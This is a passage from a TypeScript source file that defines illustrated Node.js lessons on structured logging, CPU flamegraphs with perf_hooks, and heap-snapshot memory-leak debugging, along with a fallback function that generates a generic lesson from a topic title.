      { label: 'Async JSON Buffer', sublabel: 'Non-blocking write to stdout stream', accent: 'emerald' },
      { label: 'APM Ingestion', sublabel: 'Grafana Loki / Datadog indexes trace in real time', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🏷️', title: 'FedEx Barcode Label', desc: 'Standardized barcode scanned at every checkpoint worldwide.' },
      { icon: '🩺', title: 'Electronic Health Record', desc: 'Digital medical chart with standardized ICD-10 diagnosis codes.' },
      { icon: '🏧', title: 'ATM Transaction Log', desc: 'Bank record storing timestamp, account number, and amount with PIN redacted.' },
      { icon: '📡', title: 'Flight Black Box Recorder', desc: 'Standardized flight telemetry recorded every millisecond.' }
    ],
    teachingTakeaway: 'Never use console.log in production. Use Pino for structured JSON logging and OpenTelemetry trace correlation.'
  },

  'cpu-flamegraphs-event-loop-lag': {
    title: 'The Aerial Traffic Drone & The Overloaded Truck 🚁',
    emoji: '🔥',
    tagline: 'Pinpointing CPU bottlenecks using --inspect, clinic.js, and perf_hooks.monitorEventLoopDelay().',
    storyScenario: 'Traffic on a 10-lane highway comes to a dead stop. From the ground, drivers honk and yell (p99 latency spikes to 10 seconds!). Instead of guessing, traffic engineers dispatch an aerial surveillance drone (CPU Flamegraph) with thermal heat-vision: high above, they see a single overloaded logging truck (an unmemoized JSON regex loop) blocking the center lane.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE INVISIBLE CPU HOG:
// Naive recursive algorithm buried in utility code:
function parseDeepTree(data) {
  // Consumes 85% of CPU ticks without showing up in network logs!
  return recursiveRegexTransform(data);
}`,
      description: 'Without CPU profiling, developers spend weeks guessing why latency spikes, blaming databases or networks when the bottleneck is pure JavaScript CPU hogging.'
    },
    theSolution: {
      codeSnippet: `// ✅ EVENT LOOP TELEMETRY & FLAMEGRAPHS:
// 1. Measure real-time event loop delay:
import { monitorEventLoopDelay } from 'node:perf_hooks';
const h = monitorEventLoopDelay();
h.enable();

// 2. Generate CPU profile:
// Run with: node --cpu-prof app.js
// Load .cpuprofile into Chrome DevTools to see the flamegraph!`,
      description: 'perf_hooks tracks event loop lag in nanoseconds, while V8 CPU profiles visualize flamegraphs where horizontal bar width represents time spent on CPU.'
    },
    visualSteps: [
      { label: 'Histogram Monitor', sublabel: 'monitorEventLoopDelay tracks p99 lag', accent: 'cyan' },
      { label: 'V8 Call Stack Sampling', sublabel: 'node --cpu-prof samples stack every 1ms', accent: 'purple' },
      { label: 'Flamegraph Generation', sublabel: 'Visualizes CPU time by function width', accent: 'rose' },
      { label: 'Surgical Optimization', sublabel: 'Refactors the 80% bottleneck function', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🚁', title: 'Traffic Helicopter', desc: 'Spots highway traffic bottlenecks from above.' },
      { icon: '🌡️', title: 'Thermal Imaging Camera', desc: 'Identifies which circuit breaker is overheating in an electrical box.' },
      { icon: '🏎️', title: 'F1 Telemetry Graph', desc: 'Shows where on the track the race car lost 0.3 seconds.' },
      { icon: '🌊', title: 'River Depth Sonar', desc: 'Locates shallow sandbars blocking cargo ships.' }
    ],
    teachingTakeaway: 'Monitor event loop delay with perf_hooks. Use node --cpu-prof flamegraphs to pinpoint CPU bottlenecks before scaling up hardware.'
  },

  'memory-leak-heap-snapshots': {
    title: 'The Ghost Memory Leaker in the Penthouse 👻',
    emoji: '🔍',
    tagline: 'Capturing .heapsnapshot files, finding closure leaks, and tracing detached DOM/Objects.',
    storyScenario: 'Every day your high-rise building consumes 10 extra liters of water. After 3 weeks, the building is drowning in 10,000 liters of leaked water! You don\'t guess which pipe broke; you freeze time, take an ultrasound scan of the entire plumbing system (.heapsnapshot), and compare two scans to spot the hidden leaking tap.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE CLASSIC CLOSURE ACCUMULATOR LEAK:
const leakingCache = []; // Global array never cleared!

app.get('/user', (req, res) => {
  const hugePayload = Buffer.alloc(1024 * 1024); // 1MB
  leakingCache.push(() => console.log(hugePayload.length));
  // Every request retains 1MB forever in memory!
  res.send('ok');
});`,
      description: 'Global arrays, uncleared setInterval timers, and closures retaining large scope variables prevent V8 garbage collector (Scavenger / Mark-Sweep) from reclaiming RAM, leading to inevitable OOM crashes.'
    },
    theSolution: {
      codeSnippet: `// ✅ HEAP SNAPSHOT CAPTURE & WEAK REFS:
import v8 from 'node:v8';
import fs from 'node:fs';

// 1. Capture snapshot in production:
function takeSnapshot() {
  const snapshotStream = v8.getHeapSnapshot();
  const file = fs.createWriteStream(\`heap-\${Date.now()}.heapsnapshot\`);
  snapshotStream.pipe(file);
}

// 2. Use WeakMap / WeakRef so GC can collect unused objects!
const userSessionCache = new WeakMap();`,
      description: 'Load the .heapsnapshot into Chrome DevTools Memory tab. Compare two snapshots with the "Objects allocated between Snapshot 1 and 2" filter to immediately pinpoint the constructor retaining RAM.'
    },
    visualSteps: [
      { label: 'Baseline Snapshot 1', sublabel: 'Normal steady-state RAM scan', accent: 'cyan' },
      { label: 'Synthetic Load Test', sublabel: 'k6 / autocannon sends 10,000 requests', accent: 'purple' },
      { label: 'Capture Snapshot 2', sublabel: 'v8.getHeapSnapshot() writes to disk', accent: 'rose' },
      { label: 'DevTools Comparison', sublabel: 'Inspect Retainers tree to find leak source', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🚰', title: 'Water Meter Inspector', desc: 'Read water meter before and after shutting off taps to locate hidden pipe leak.' },
      { icon: '📸', title: 'Before & After Photo', desc: 'Spot the difference between two crime scene photographs.' },
      { icon: '🗄️', title: 'Office Filing Cabinet', desc: 'Archiving files into temporary boxes that get purged every quarter.' },
      { icon: '⚖️', title: 'Luggage Weigh Scale', desc: 'Weighing suitcases before check-in to avoid overweight baggage fees.' }
    ],
    teachingTakeaway: 'Never use unbounded in-memory caches without eviction (LRU / TTL). Use WeakMap for object associations and capture heap snapshots before restarting crashing containers.'
  }
};

export function getStoryForTopic(topicId: string, title: string, analogy: string): VisualStory {
  if (visualStories[topicId]) {
    return visualStories[topicId];
  }

  return {
    title: `${title} 🚀`,
    emoji: '⚡',
    tagline: `Mastering the internal mechanics and high-performance patterns of ${title}.`,
    storyScenario: analogy || `Imagine working in a high-throughput production Node.js service where every microsecond matters. ${title} is the architectural keystone that separates amateur scripts from enterprise systems.`,
    theProblemWithoutIt: {
      codeSnippet: `// ❌ ANTI-PATTERN WITHOUT ${title.toUpperCase()}:
// Naive implementation that degrades throughput or causes race conditions:
async function processWithoutStrategy(data) {
  return doHeavyWorkUnsafely(data);
}`,
      description: `Without understanding ${title}, systems suffer from event loop blockage, memory leaks, unhandled rejections, or high latency under concurrent production traffic.`
    },
    theSolution: {
      codeSnippet: `// ✅ PRODUCTION-GRADE ARCHITECTURE WITH ${title.toUpperCase()}:
import { pipeline } from 'node:stream/promises';

export async function processWithBestPractices(data) {
  return safeEngineExecution(data);
}`,
      description: `Implementing ${title} correctly ensures predictable resource consumption, resilient error propagation, and blistering sub-millisecond p99 execution.`
    },
    visualSteps: [
      { label: 'Input Ingress', sublabel: 'Receives event or data stream', accent: 'cyan' },
      { label: 'Engine Boundary', sublabel: 'Executes via optimized V8 / Libuv runtime', accent: 'purple' },
      { label: 'Resource Safety', sublabel: 'Guarantees memory & error boundaries', accent: 'emerald' },
      { label: 'Fast Completion', sublabel: 'Emits response to caller without blocking', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '⚙️', title: 'Precision Gearbox', desc: 'Ensures mechanical power transfers without stripping internal teeth.' },
      { icon: '🛡️', title: 'Surge Protector', desc: 'Guards delicate circuitry from unexpected electrical spikes.' },
      { icon: '🚦', title: 'Smart Traffic Controller', desc: 'Coordinates complex vehicle intersections smoothly.' },
      { icon: '📦', title: 'Automated Fulfillment', desc: 'Packages flow through sorting conveyor systems without human jams.' }
    ],
    teachingTakeaway: `Master ${title} to ensure your Node.js backend operates with maximum throughput, zero memory leaks, and crystal-clear architectural boundaries.`
  };
}
